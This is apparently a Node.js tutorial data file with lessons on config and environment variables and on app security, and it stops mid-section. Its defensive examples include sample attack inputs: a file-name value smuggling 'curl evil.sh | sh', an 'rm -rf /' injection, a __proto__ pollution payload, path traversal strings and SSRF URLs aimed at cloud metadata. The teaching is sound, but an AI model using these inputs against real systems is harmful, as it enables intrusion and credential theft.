// Node.js lessons — 🚢 Production & scale (prod).
(function (SD) {
  'use strict';
  SD.ndAdd([

    // ───────────────────────────── config ─────────────────────────────

    {
      id: 'config',
      stage: 'prod',
      level: 1,
      e: '⚙️',
      title: 'Configuration & the 12-factor way',
      one: 'Keep everything that changes between environments — ports, URLs, credentials, feature flags — out of your code, read it from the environment, and validate it the moment the process starts.',
      why: 'Hard-coded URLs and committed <code>.env</code> files are among the most common causes of leaked credentials and “works on my machine” bugs. A typo in an env var that is only read deep inside a request handler can hide until the first real request at 3 a.m. Loading and validating config <b>once, at startup</b> turns that into a loud crash during the deploy — when rolling back is cheap and nobody’s order has failed yet.',
      analogy: { e: '🧳', t: 'Your app is a traveller and config is the suitcase. The traveller (the code) is the same person in every city; only the suitcase changes — a swimsuit for staging, a suit for production. You check the suitcase at the airport (startup), not after you land and discover the passport is missing (first request).' },
      sections: [
        {
          h: 'What counts as config — and where it lives',
          p: '<p>The <b>Twelve-Factor App</b> rule is simple: <b>config is anything that varies between deploys</b> — database URLs, API keys, the port, log level, feature flags. Code is everything that stays the same. Config goes in <b>environment variables</b>; code goes in git.</p><p>A quick test: <i>could you make the repo public right now without leaking a single credential?</i> If not, some config is hiding in your code.</p><p>In Node you read env vars from <code>process.env</code>. Two things trip everyone up:</p><ul><li>Values are <b>always strings</b> (or <code>undefined</code>). <code>"false"</code> is truthy and <code>"25"</code> is not a number.</li><li>Reading <code>process.env</code> all over the codebase makes it impossible to see what the app needs. Read it in <b>one module</b>, convert types there, and export a typed object.</li></ul>',
          code: `// process.env values are ALWAYS strings (or undefined)
process.env.MAX_UPLOAD_MB = 25;                        // assign a number...
console.log(typeof process.env.MAX_UPLOAD_MB);         // ...it is stored as "25"

process.env.FEATURE_NEW_CHECKOUT = 'false';
console.log(Boolean(process.env.FEATURE_NEW_CHECKOUT)); // non-empty string => true!
console.log(process.env.FEATURE_NEW_CHECKOUT === 'true'); // compare explicitly

console.log(process.env.SMTP_HOST);                    // not set => undefined
console.log(Number(process.env.SMTP_PORT));            // Number(undefined) => NaN`,
          lang: 'mjs',
          out: `string
true
false
undefined
NaN`,
        },
        {
          h: 'Load .env files with --env-file',
          p: '<p>For local development you keep variables in a <code>.env</code> file. Node can load it itself — no package needed — with <code>--env-file</code> (added in Node 20.6, marked stable in 24.10 / 22.21). The rules:</p><ul><li>A variable that is <b>already set in the real environment wins</b> over the file. That is what lets production (or your shell) override local defaults.</li><li>You can pass several files; <b>later files override earlier ones</b>.</li><li>A missing file is a startup error. Use <code>--env-file-if-exists</code> (Node 22.9+) for optional files like <code>.env.local</code>.</li></ul>',
          code: `# .env  (local development only — never commit it)
#   PORT=3000
#   DATABASE_URL=postgres://app:devpass@localhost:5432/shop
#   LOG_LEVEL=debug
# .env.local
#   LOG_LEVEL=trace

# show-env.mjs prints PORT (and its type), LOG_LEVEL and the DB host

node --env-file=.env show-env.mjs
node --env-file=.env --env-file=.env.local show-env.mjs   # later file wins
LOG_LEVEL=info node --env-file=.env show-env.mjs          # real env var wins
node --env-file=missing.env show-env.mjs                  # exits with code 9
node --env-file-if-exists=missing.env -e "console.log('started anyway')"`,
          lang: 'sh',
          out: `PORT      = 3000 string
LOG_LEVEL = debug
DB host   = localhost:5432
PORT      = 3000 string
LOG_LEVEL = trace
DB host   = localhost:5432
PORT      = 3000 string
LOG_LEVEL = info
DB host   = localhost:5432
node: missing.env: not found
missing.env not found. Continuing without it.
started anyway`,
          tip: 'The file format is the usual <code>KEY=value</code>: <code>#</code> starts a comment, values may be quoted, double-quoted values can span lines, and a leading <code>export</code> is ignored.',
        },
        {
          h: 'process.loadEnvFile(), util.parseEnv() and dotenv',
          p: '<p>If you can’t change the start command (some test runners, scripts, notebooks), load the file from code with <code>process.loadEnvFile()</code>. Like the flag, it does <b>not</b> overwrite variables that are already set. <code>util.parseEnv()</code> parses <code>.env</code>-style text into a plain object without touching <code>process.env</code>.</p><p>The <b>dotenv</b> package was the standard way to do this for a decade and is still fine — especially for very old Node versions or when you want extras like variable expansion (<code>dotenv-expand</code>). For new projects on Node 22+ the built-ins are enough.</p>',
          code: `import { parseEnv } from 'node:util';

// Load .env into process.env at runtime (no flag needed)
process.loadEnvFile('.env');            // defaults to ./.env if you pass nothing
console.log(process.env.PORT);

// Or just parse a string without touching process.env
console.log(parseEnv('API_URL=https://api.example.com\\nRETRIES=3'));

// The classic package equivalent:
//   import 'dotenv/config';            // npm i dotenv`,
          lang: 'mjs',
          out: `3000
{ API_URL: 'https://api.example.com', RETRIES: '3' }`,
        },
        {
          h: 'Validate at startup and fail fast',
          p: '<p>Read and check <b>all</b> config in one place before the server starts listening. If anything is missing or malformed, print <b>every</b> problem (not just the first) and exit with a non-zero code. The deploy fails, the old version keeps serving traffic, and the error message tells you exactly what to fix.</p><p>Freeze the result so nobody “fixes” config by mutating it at runtime.</p>',
          code: `// config.mjs — parse + validate config once, from a plain env object
function loadConfig(env) {
  const errors = [];

  const port = Number(env.PORT ?? 3000);
  if (!Number.isInteger(port) || port < 1 || port > 65535) errors.push(\`PORT must be 1-65535, got "\${env.PORT}"\`);

  let databaseUrl;
  if (!env.DATABASE_URL) errors.push('DATABASE_URL is required');
  else if (!URL.canParse(env.DATABASE_URL) || !env.DATABASE_URL.startsWith('postgres://')) errors.push('DATABASE_URL must be a postgres:// URL');
  else databaseUrl = env.DATABASE_URL;

  const logLevel = env.LOG_LEVEL ?? 'info';
  if (!['debug', 'info', 'warn', 'error'].includes(logLevel)) errors.push(\`LOG_LEVEL "\${logLevel}" is not allowed\`);

  if (errors.length) throw new Error('Invalid config:\\n  - ' + errors.join('\\n  - '));
  return Object.freeze({ port, databaseUrl, logLevel });
}

// Good env
console.log(loadConfig({ PORT: '8080', DATABASE_URL: 'postgres://app@db:5432/shop' }));

// Broken env: report EVERY problem at once
try {
  loadConfig({ PORT: 'eighty', DATABASE_URL: 'mysql://db:3306', LOG_LEVEL: 'verbose' });
} catch (err) {
  console.error(err.message);
  // in the real app: process.exit(1)  — crash at boot, not on the first request
}`,
          lang: 'mjs',
          out: `{
  port: 8080,
  databaseUrl: 'postgres://app@db:5432/shop',
  logLevel: 'info'
}
Invalid config:
  - PORT must be 1-65535, got "eighty"
  - DATABASE_URL must be a postgres:// URL
  - LOG_LEVEL "verbose" is not allowed`,
        },
        {
          h: 'Schema validation with zod',
          p: '<p>Hand-written checks get long fast. A schema library such as <b>zod</b> (or valibot, or Ajv with JSON Schema) describes the shape once, coerces strings into numbers and booleans, applies defaults, and gives you a TypeScript type for free.</p><p>Watch booleans: <code>z.coerce.boolean()</code> uses JavaScript truthiness, so the string <code>"false"</code> becomes <code>true</code>. Accept only <code>"true"</code>/<code>"false"</code> explicitly, as below (zod 4 also has <code>z.stringbool()</code> for this).</p>',
          code: `// config.mjs — npm i zod
import { z } from 'zod';

const Env = z.object({
  NODE_ENV: z.enum(['development', 'test', 'production']).default('development'),
  PORT: z.coerce.number().int().min(1).max(65535).default(3000),
  DATABASE_URL: z.string().url(),
  REDIS_URL: z.string().url().optional(),
  LOG_LEVEL: z.enum(['debug', 'info', 'warn', 'error']).default('info'),
  ENABLE_NEW_CHECKOUT: z.enum(['true', 'false']).default('false').transform((v) => v === 'true'),
  JWT_SECRET: z.string().min(32, 'must be at least 32 characters'),
});

const parsed = Env.safeParse(process.env);
if (!parsed.success) {
  console.error('Invalid environment configuration:');
  for (const issue of parsed.error.issues) {
    console.error(\`  \${issue.path.join('.')}: \${issue.message}\`);  // never print the values!
  }
  process.exit(1);
}

export const config = Object.freeze(parsed.data);
// elsewhere: import { config } from './config.mjs'; config.PORT is a number`,
          lang: 'mjs',
          tip: 'Import <code>config.mjs</code> first thing in your entry file. If it exits, nothing else (DB pools, servers, timers) has started, so the process dies cleanly.',
        },
        {
          h: 'NODE_ENV: what it actually changes',
          p: '<p><code>NODE_ENV</code> is a <b>convention</b>, not a Node feature. Node itself never reads it — in a plain script it is simply <code>undefined</code>. Libraries and tools read it:</p><table class="cmp-table"><tr><th>Who reads it</th><th>What <code>NODE_ENV=production</code> does</th></tr><tr><td><b>npm</b></td><td><code>npm install</code> / <code>npm ci</code> skip <code>devDependencies</code> (the default for <code>--omit</code> becomes <code>dev</code>).</td></tr><tr><td><b>Express</b></td><td>Caches view templates and returns terse error pages without stack traces.</td></tr><tr><td><b>Bundlers / React / Vue</b></td><td>Strip development-only warnings and checks, making bundles smaller and faster.</td></tr><tr><td><b>Many other libraries</b></td><td>Turn off debug helpers, pretty logging, extra validation.</td></tr></table><p>So: set <code>NODE_ENV=production</code> on <b>every</b> deployed environment, including staging, so staging behaves like production. To know <i>which</i> environment you are in, use a separate variable such as <code>APP_ENV=staging</code>.</p>',
          code: `node -e "console.log(process.env.NODE_ENV)"     # Node itself sets nothing
NODE_ENV=production node -e "console.log(process.env.NODE_ENV)"`,
          lang: 'sh',
          out: `undefined
production`,
        },
        {
          h: 'Secrets: never in git',
          p: '<ul><li>Add <code>.env</code> and <code>.env.*</code> to <code>.gitignore</code> on day one. Commit a <code>.env.example</code> with every key and fake values so new developers know what to set.</li><li>In production, store secrets in a <b>secret manager</b> — AWS Secrets Manager / SSM Parameter Store, Google Secret Manager, Azure Key Vault, HashiCorp Vault — and let the platform inject them as env vars or mounted files at runtime.</li><li>Kubernetes Secrets are only base64-encoded by default; enable encryption at rest and restrict who can read them.</li><li><b>Never log config objects.</b> Log the keys you loaded, not the values.</li><li>If a secret ever lands in git, <b>rotate it</b>. Deleting the commit is not enough — clones, forks and CI caches already have it.</li></ul><p>Many platforms mount secrets as files (Docker and Kubernetes secrets, for example under <code>/run/secrets/</code>). A common convention, used by many official Docker images, is <code>NAME_FILE</code> pointing at the file:</p>',
          code: `// secrets.mjs — support both DB_PASSWORD and DB_PASSWORD_FILE
import { readFileSync } from 'node:fs';

export function secret(name) {
  const file = process.env[\`\${name}_FILE\`];
  if (file) return readFileSync(file, 'utf8').trim();  // sync is fine: this runs once, at startup
  return process.env[name];
}

// .gitignore           # .env.example (committed)
// .env                 # DATABASE_URL=postgres://user:password@localhost:5432/shop
// .env.*               # JWT_SECRET=change-me-to-32-plus-random-characters
// !.env.example        # LOG_LEVEL=debug`,
          lang: 'mjs',
        },
        {
          h: 'Per-environment config without chaos',
          p: '<p>Build <b>one artifact</b> (a Docker image, a zip) and promote the same artifact from staging to production. Only the environment changes. If you rebuild per environment you are testing one thing and shipping another.</p><p>A sane layering, from lowest to highest priority:</p><ol><li><b>Defaults in code</b> (in the schema) — safe values for development.</li><li><b>.env files</b> — local development only.</li><li><b>Real environment variables</b> — set by the platform in staging and production.</li></ol><p>Avoid <code>config.production.json</code>-style files that bake environment details into the image, and avoid <code>if (env === \'staging\')</code> branches in business logic — prefer explicit flags such as <code>ENABLE_NEW_CHECKOUT</code>.</p>',
          code: `{
  "scripts": {
    "dev": "node --watch --env-file=.env --env-file-if-exists=.env.local src/server.js",
    "test": "node --env-file=.env.test --test",
    "start": "node src/server.js"
  }
}`,
          lang: 'json',
          tip: '<code>start</code> loads no file at all: in production the platform provides real env vars, and a stray <code>.env</code> baked into the image should never be read.',
        },
      ],
      gotchas: [
        '<code>Boolean(process.env.X)</code> is <code>true</code> for <code>"false"</code> and <code>"0"</code>. Compare against the exact string you expect.',
        'Env vars already set in the shell or container <b>beat</b> <code>--env-file</code> and <code>process.loadEnvFile()</code>. If a value “won’t change”, check <code>echo $VAR</code> / <code>printenv</code> first.',
        '<code>NODE_ENV=production</code> during <code>npm ci</code> skips devDependencies, so a build step that needs TypeScript or a bundler will fail. Build in a stage with dev deps, then install production deps separately.',
        'Using <code>NODE_ENV=staging</code> makes libraries behave like development. Keep <code>NODE_ENV=production</code> and add <code>APP_ENV</code>.',
        'Printing the whole config (or <code>process.env</code>) in a startup log line leaks every secret into your log platform.',
        'Docker <code>ENV</code> and <code>ARG</code> values are visible in image layers and <code>docker history</code>. Don’t pass secrets that way.',
      ],
      tryit: [
        { task: 'Create <code>.env</code> with <code>PORT=4000</code> and print the port as a <b>number</b> using <code>--env-file</code>. Then override it to 5000 from the shell without editing the file.', sol: `# .env -> PORT=4000
node --env-file=.env -e "console.log(Number(process.env.PORT) + 1)"   # 4001
PORT=5000 node --env-file=.env -e "console.log(Number(process.env.PORT) + 1)"   # 5001`, lang: 'sh' },
        { task: 'Write a <code>bool(name, defaultValue)</code> helper that accepts only <code>"true"</code> or <code>"false"</code> and throws on anything else.', sol: `function bool(name, defaultValue) {
  const v = process.env[name];
  if (v === undefined || v === '') return defaultValue;
  if (v === 'true') return true;
  if (v === 'false') return false;
  throw new Error(\`\${name} must be "true" or "false", got "\${v}"\`);
}
console.log(bool('ENABLE_NEW_CHECKOUT', false));` },
        { task: 'Make the app refuse to start in production if <code>JWT_SECRET</code> is shorter than 32 characters, but allow a short default in development.', hint: 'Check <code>NODE_ENV</code> inside your config module.', sol: `const isProd = process.env.NODE_ENV === 'production';
const jwtSecret = process.env.JWT_SECRET ?? (isProd ? '' : 'dev-only-secret');
if (isProd && jwtSecret.length < 32) {
  console.error('JWT_SECRET must be at least 32 characters in production');
  process.exit(1);
}` },
        { task: 'Use <code>util.parseEnv</code> to check that every key in <code>.env.example</code> is present in your current environment, and list the missing ones.', sol: `import { readFileSync } from 'node:fs';
import { parseEnv } from 'node:util';

const expected = Object.keys(parseEnv(readFileSync('.env.example', 'utf8')));
const missing = expected.filter((k) => process.env[k] === undefined);
console.log(missing.length ? 'Missing: ' + missing.join(', ') : 'All set');`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'You run <code>LOG_LEVEL=warn node --env-file=.env app.js</code> and <code>.env</code> contains <code>LOG_LEVEL=debug</code>. What is <code>process.env.LOG_LEVEL</code>?', opts: ['warn', 'debug', 'undefined', 'Node throws because of the conflict'], a: 0, why: 'Variables already present in the environment take precedence over values from the file.' },
        { q: 'What does Node.js core do differently when <code>NODE_ENV=production</code>?', opts: ['Enables JIT optimisations', 'Disables source maps', 'Nothing — Node itself ignores NODE_ENV; libraries and npm read it', 'Turns off console.log'], a: 2, why: 'NODE_ENV is a convention read by npm, Express, bundlers and others. Node core does not look at it.' },
        { q: 'Why validate all config at startup rather than when each value is first used?', opts: ['It is faster at runtime', 'A bad deploy fails immediately and visibly, before serving traffic, instead of failing on some later request', 'Node requires it', 'It encrypts the values'], a: 1, why: 'Fail fast: a crash at boot stops the rollout while the previous version keeps serving users.' },
        { q: 'A secret was committed to git last week and the commit was then deleted. What must you do?', opts: ['Nothing, it is gone', 'Force-push to rewrite history and you are done', 'Rotate (replace) the secret — copies may exist in clones, forks and caches', 'Add it to .gitignore'], a: 2, why: 'Once pushed, assume it is compromised. Rewriting history helps hygiene, but only rotation makes the old value useless.' },
        { q: 'Which flag loads <code>.env.local</code> only if it exists?', opts: ['--env-file=.env.local?', '--env-file-optional=.env.local', '--env-file-if-exists=.env.local', '--optional-env=.env.local'], a: 2, why: '<code>--env-file-if-exists</code> (Node 22.9+) skips a missing file with a notice instead of exiting.' },
        { q: 'How should staging differ from production?', opts: ['Different Docker image built with staging settings', 'NODE_ENV=staging', 'Same image, NODE_ENV=production, different env var values (and e.g. APP_ENV=staging)', 'Staging should use .env files committed to the repo'], a: 2, why: 'Build once, deploy many. Only the environment differs, so what you tested is exactly what you ship.' },
      ],
      keywords: ['twelve-factor', 'process.env', '--env-file', '--env-file-if-exists', 'process.loadEnvFile', 'dotenv', 'fail fast', 'zod', 'NODE_ENV', 'secret manager', '.env.example', 'build once, deploy many'],
      docs: [
        ['Node.js CLI: --env-file', 'https://nodejs.org/api/cli.html#--env-filefile'],
        ['process.loadEnvFile()', 'https://nodejs.org/api/process.html#processloadenvfilepath'],
        ['util.parseEnv()', 'https://nodejs.org/api/util.html#utilparseenvcontent'],
        ['zod', 'https://github.com/colinhacks/zod'],
        ['dotenv', 'https://github.com/motdotla/dotenv'],
      ],
      related: ['process-env', 'security', 'deploy', 'typescript'],
    },

    // ───────────────────────────── security ─────────────────────────────

    {
      id: 'security',
      stage: 'prod',
      level: 2,
      e: '🛡️',
      title: 'Security for Node apps',
      one: 'Most Node breaches come from a short list — injection, broken auth, path traversal, SSRF, prototype pollution, ReDoS and poisoned dependencies — and each has a simple, boring defence.',
      why: 'A Node service usually holds database credentials, cloud keys and user data, and it pulls in hundreds of packages written by strangers. Attackers don’t need a zero-day: an unparameterised query, a file route that accepts <code>../</code>, or a hijacked dependency’s <code>postinstall</code> script is enough. Knowing the common patterns lets you spot them in code review in seconds.',
      analogy: { e: '🏰', t: 'Security is a castle with several walls, not one big door. Validation is the moat, auth is the gate, least privilege is the locked inner rooms, and dependency hygiene is checking the supply carts. If one wall falls, the next one still holds.' },
      sections: [
        {
          h: 'The risks that actually hit Node apps',
          p: '<p>The <b>OWASP Top 10</b> is the standard list of web risks. Here is what the important ones look like in Node:</p><table class="cmp-table"><tr><th>Risk</th><th>Node example</th><th>Defence</th></tr><tr><td><b>Injection</b></td><td>String-built SQL; <code>exec(`convert ${name}`)</code></td><td>Parameterised queries; <code>execFile</code> with an args array</td></tr><tr><td><b>Broken access control / auth</b></td><td>Checking “logged in” but not “owns this order”; JWTs verified without pinning the algorithm</td><td>Authorise every request on the server; well-tested auth libraries</td></tr><tr><td><b>Path traversal</b></td><td><code>res.sendFile(req.query.file)</code> with <code>../../.env</code></td><td>Resolve, then check the path stays inside a base folder</td></tr><tr><td><b>SSRF</b></td><td>“Import image from URL” fetching <code>http://169.254.169.254/</code></td><td>Allowlist hosts and protocols</td></tr><tr><td><b>Prototype pollution</b></td><td>Deep-merging user JSON with a <code>__proto__</code> key</td><td>Block dangerous keys; <code>Object.create(null)</code>; <code>Map</code></td></tr><tr><td><b>ReDoS</b></td><td>A regex with nested quantifiers on user input freezes the event loop</td><td>Simple regexes, input length limits, linear-time engines</td></tr><tr><td><b>Vulnerable components</b></td><td>Old or malicious npm packages</td><td>Lockfiles, <code>npm ci</code>, audits, updates, fewer deps</td></tr><tr><td><b>Misconfiguration</b></td><td>Stack traces in responses, root user, debug port open</td><td><code>NODE_ENV=production</code>, non-root, headers</td></tr></table><p>Remember that a blocked event loop is a denial of service: in Node, one slow regex or a huge <code>JSON.parse</code> stalls <b>every</b> user, not just the attacker.</p>',
          tip: 'Passwords: hash with <code>crypto.scrypt</code>, argon2 or bcrypt — never a plain SHA-256. Compare secrets and tokens with <code>crypto.timingSafeEqual</code>. Session cookies should be <code>HttpOnly</code>, <code>Secure</code> and <code>SameSite</code>. The <b>auth</b> lesson covers this in depth.',
        },
        {
          h: 'Injection: SQL and shell commands',
          p: '<p>Injection happens when user input is glued into a string that another system <b>interprets</b> — SQL, a shell, a template. The fix is always the same idea: send the <b>code</b> and the <b>data</b> separately.</p><ul><li><b>SQL</b>: use placeholders (<code>$1</code> in pg, <code>?</code> in mysql2). The driver sends values separately and the database never parses them as SQL. ORMs and query builders do this for you — until you use their “raw” escape hatch.</li><li><b>Shell</b>: <code>exec()</code> runs a string through <code>/bin/sh</code>, so <code>; rm -rf /</code> works. <code>execFile()</code> / <code>spawn()</code> without <code>shell: true</code> pass arguments directly to the program, with no shell parsing.</li></ul>',
          code: `import pg from 'pg';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const pool = new pg.Pool();
const execFileAsync = promisify(execFile);

// ❌ email = "' OR '1'='1" returns every user
// await pool.query(\`SELECT * FROM users WHERE email = '\${email}'\`);

// ✅ parameterised: the value can never change the SQL
export async function findUser(email) {
  const { rows } = await pool.query('SELECT id, email FROM users WHERE email = $1', [email]);
  return rows[0];
}

// ❌ exec(\`convert \${upload} -resize 200x200 thumb.png\`)  — "a.png; curl evil.sh | sh"
// ✅ no shell: each argument is passed as-is to the program
export async function makeThumbnail(uploadPath) {
  await execFileAsync('convert', [uploadPath, '-resize', '200x200', 'thumb.png']);
}`,
          lang: 'mjs',
        },
        {
          h: 'Path traversal',
          p: '<p>Any time a request decides <b>which file</b> to read or write, an attacker will try <code>../</code> to escape the folder — often URL-encoded as <code>..%2f</code>. <code>path.join()</code> does not protect you: it happily resolves <code>public/../.env</code> to <code>.env</code>.</p><p>The safe pattern: decode, <b>resolve</b> to an absolute path, then check the result still starts with your base folder plus a separator (so <code>/app/public-secrets</code> doesn’t pass a check for <code>/app/public</code>).</p>',
          code: `import path from 'node:path';

const PUBLIC_DIR = path.resolve('public');

// Resolve the user-supplied path, then make sure it is still inside PUBLIC_DIR
function safeJoin(userPath) {
  const full = path.resolve(PUBLIC_DIR, '.' + path.sep + userPath);
  if (full !== PUBLIC_DIR && !full.startsWith(PUBLIC_DIR + path.sep)) {
    throw new Error('Path traversal blocked: ' + userPath);
  }
  return full;
}

for (const p of ['index.html', 'css/site.css', '../.env', '/etc/passwd', '..%2f.env']) {
  try {
    console.log('ok     ', path.relative(PUBLIC_DIR, safeJoin(decodeURIComponent(p))));
  } catch (err) {
    console.log('BLOCKED', p);
  }
}`,
          lang: 'mjs',
          out: `ok      index.html
ok      css/site.css
BLOCKED ../.env
ok      etc/passwd
BLOCKED ..%2f.env`,
          tip: 'Notice <code>/etc/passwd</code> became <code>public/etc/passwd</code> — harmless. Even better: serve static files with a well-tested middleware (<code>express.static</code>, <code>@fastify/static</code>) and store uploads under generated IDs, never user-chosen names.',
        },
        {
          h: 'SSRF: when your server fetches URLs for users',
          p: '<p><b>Server-Side Request Forgery</b> happens when users can make your server call a URL — webhooks, “import from URL”, link previews, PDF renderers. Your server sits inside the network, so the attacker can reach things they can’t reach directly: the cloud <b>metadata endpoint</b> (<code>169.254.169.254</code>, which can hand out cloud credentials), Redis on <code>localhost</code>, internal admin APIs.</p><p>Best defence: an <b>allowlist</b> of exact hostnames and <code>https:</code> only. If you must allow arbitrary hosts, also resolve DNS and reject private, loopback and link-local IPs, disable or re-check redirects, and run the fetcher in an isolated network.</p>',
          code: `// ssrf.mjs — only fetch URLs the business actually needs
const ALLOWED_HOSTS = new Set(['images.example-cdn.com', 'api.partner.example']);

function checkOutboundUrl(input) {
  let url;
  try { url = new URL(input); } catch { return 'rejected: not a URL'; }
  if (url.protocol !== 'https:') return \`rejected: protocol \${url.protocol}\`;
  if (!ALLOWED_HOSTS.has(url.hostname)) return \`rejected: host \${url.hostname}\`;
  return 'allowed';
}

for (const u of [
  'https://images.example-cdn.com/cat.png',
  'http://169.254.169.254/latest/meta-data/',     // cloud metadata endpoint
  'https://images.example-cdn.com@evil.example/', // userinfo trick
  'file:///etc/passwd',
  'https://localhost:6379/',
]) console.log(checkOutboundUrl(u).padEnd(32), u);`,
          lang: 'mjs',
          out: `allowed                          https://images.example-cdn.com/cat.png
rejected: protocol http:         http://169.254.169.254/latest/meta-data/
rejected: host evil.example      https://images.example-cdn.com@evil.example/
rejected: protocol file:         file:///etc/passwd
rejected: host localhost         https://localhost:6379/`,
          tip: 'Always parse with <code>new URL()</code> and check <code>url.hostname</code>. String checks like <code>input.startsWith(\'https://images.example-cdn.com\')</code> are fooled by the <code>@</code> trick above.',
        },
        {
          h: 'Prototype pollution and ReDoS',
          p: '<p><b>Prototype pollution</b> is a JavaScript-specific bug. <code>JSON.parse</code> creates a real key named <code>__proto__</code>; a naive deep-merge then walks into <code>Object.prototype</code> and adds properties to <b>every object in the process</b>. Suddenly <code>user.isAdmin</code> is <code>true</code> for everyone.</p><p>Defences: reject <code>__proto__</code>, <code>constructor</code> and <code>prototype</code> keys; use <code>Object.create(null)</code> or <code>Map</code> for lookup tables; check <code>Object.hasOwn()</code>; validate request bodies against a strict schema so unknown keys are dropped. Node also has <code>--disable-proto=delete</code> to remove the <code>__proto__</code> accessor entirely.</p><p><b>ReDoS</b> (regular-expression denial of service): regexes with nested quantifiers like <code>/^(a+)+$/</code> can take exponential time on crafted input, and V8’s regex engine runs on the main thread. Keep regexes simple, cap input length before matching, and for user-supplied patterns use a linear-time engine such as the <code>re2</code> package.</p>',
          code: `// A naive "deep merge" — the kind found in many old utility libraries
function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] ??= {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// Attacker-controlled JSON body: JSON.parse creates a real own key "__proto__"
const body = JSON.parse('{"__proto__": {"isAdmin": true}}');
merge({}, body);

const user = {};              // a brand-new, unrelated object...
console.log(user.isAdmin);    // ...is now an admin
console.log(Object.prototype.isAdmin);`,
          lang: 'mjs',
          out: `true
true`,
        },
        {
          h: 'Headers, input validation and rate limiting',
          p: '<p>Three cheap layers every HTTP API should have:</p><ul><li><b>Security headers</b> with <b>helmet</b> (Express) or <code>@fastify/helmet</code>: <code>Content-Security-Policy</code>, <code>Strict-Transport-Security</code>, <code>X-Content-Type-Options: nosniff</code>, frame protection, a strict <code>Referrer-Policy</code>, and removal of <code>X-Powered-By</code>.</li><li><b>Input validation</b> at the edge: a schema for every body, query and param (zod, Ajv, Fastify’s built-in JSON Schema). Reject unknown fields, cap string lengths and array sizes, and limit body size.</li><li><b>Rate limiting</b>: a general limit per IP or API key, and a much stricter one on login, signup and password reset to slow brute force and credential stuffing. With several instances, the counter must live in a shared store such as Redis (see the scaling lesson).</li></ul>',
          code: `import express from 'express';
import helmet from 'helmet';                 // npm i helmet
import { rateLimit } from 'express-rate-limit'; // npm i express-rate-limit
import { z } from 'zod';

const app = express();
app.set('trust proxy', 1);                   // behind ONE proxy/LB: use the real client IP
app.use(helmet());                           // sensible security headers
app.use(express.json({ limit: '100kb' }));   // refuse huge bodies

app.use(rateLimit({ windowMs: 60_000, limit: 300, standardHeaders: 'draft-7', legacyHeaders: false }));
const loginLimiter = rateLimit({ windowMs: 15 * 60_000, limit: 10 });

const Login = z.object({
  email: z.string().email().max(254),
  password: z.string().min(8).max(200),
}).strict();                                 // unknown keys (like __proto__) are an error

app.post('/login', loginLimiter, (req, res) => {
  const parsed = Login.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: 'invalid body' });
  // ... verify credentials with a slow password hash ...
  res.json({ ok: true });
});

app.listen(3000);`,
          lang: 'mjs',
          tip: '<code>trust proxy</code> must match your real setup. Trusting every <code>X-Forwarded-For</code> header lets attackers fake their IP and dodge the rate limiter.',
        },
        {
          h: 'Supply chain: your dependencies are your code',
          p: '<p>A typical app installs hundreds of transitive packages, and any of them can run code on your laptop and CI <b>at install time</b> through <code>preinstall</code>/<code>postinstall</code> scripts. In 2025, phished maintainer accounts were used to publish malicious versions of extremely popular packages (including <code>chalk</code> and <code>debug</code>), and a self-spreading worm abused install scripts to steal tokens.</p><ul><li><b>Commit the lockfile</b> and install with <code>npm ci</code> in CI and Docker: exact versions, fails if <code>package.json</code> and the lock disagree.</li><li><b>Audit</b>: <code>npm audit</code> for known CVEs; <code>npm audit signatures</code> to verify registry signatures and provenance attestations. Automate updates with Dependabot or Renovate.</li><li><b>Provenance</b>: packages published from CI with <code>npm publish --provenance</code> show which repo and workflow built them on npmjs.com.</li><li><b>Typosquatting</b>: <code>crossenv</code> vs <code>cross-env</code>. Copy names from the official docs, check weekly downloads and the repo link before adding a package.</li><li><b>Install scripts</b>: <code>--ignore-scripts</code> (or <code>ignore-scripts=true</code> in <code>.npmrc</code>) stops them; pnpm 10 blocks dependency install scripts by default unless you allow them.</li><li>Fewer dependencies = smaller attack surface. Node now has <code>fetch</code>, a test runner, <code>parseArgs</code>, <code>--env-file</code> and more built in.</li></ul>',
          code: `npm ci                         # exact install from package-lock.json
npm ci --ignore-scripts        # ...without running any install scripts
npm audit --audit-level=high   # non-zero exit if high/critical issues exist (good for CI)
npm audit signatures           # verify registry signatures + provenance
npm ls some-package            # why is this (transitive) package here?
npm outdated                   # what can be updated

# .npmrc (project or user level)
#   ignore-scripts=true`,
          lang: 'sh',
          tip: 'With <code>ignore-scripts</code> on, packages that genuinely need a build step (native addons like <code>bcrypt</code> or <code>sharp</code>) may need <code>npm rebuild &lt;name&gt;</code> afterwards. Allow them explicitly rather than turning scripts back on globally.',
        },
        {
          h: 'The Node permission model',
          p: '<p>Start Node with <code>--permission</code> and the process can’t touch the file system, spawn child processes, start workers or load native addons unless you allow it: <code>--allow-fs-read</code>, <code>--allow-fs-write</code>, <code>--allow-child-process</code>, <code>--allow-worker</code>, <code>--allow-addons</code>, <code>--allow-wasi</code>. It became stable in Node 23.5 / 22.13 (earlier versions used <code>--experimental-permission</code>). Newer releases add more scopes such as <code>--allow-net</code> for network access — check <code>node --help</code> on your version, because on Node 24 the network is <b>not</b> restricted.</p><p>The docs call it a <b>seat belt</b>, not a sandbox: it stops <i>trusted</i> code from accidentally doing things, but it does not protect against malicious code. Real isolation still comes from containers, non-root users and network policies.</p>',
          code: `// perm.mjs — run with:
//   node --permission --allow-fs-read=./public perm.mjs
import { readFile } from 'node:fs/promises';

console.log('read public?', process.permission.has('fs.read', './public/index.html'));
console.log('write?      ', process.permission.has('fs.write'));
console.log('spawn?      ', process.permission.has('child'));

try {
  await readFile('.env', 'utf8');           // outside the allowed folder
} catch (err) {
  console.log(err.code, err.permission, err.resource);
}`,
          lang: 'mjs',
          out: `read public? true
write?       false
spawn?       false
ERR_ACCESS_DENIED FileSystemRead .env`,
        },
        {
          h: 'Runtime hygiene',
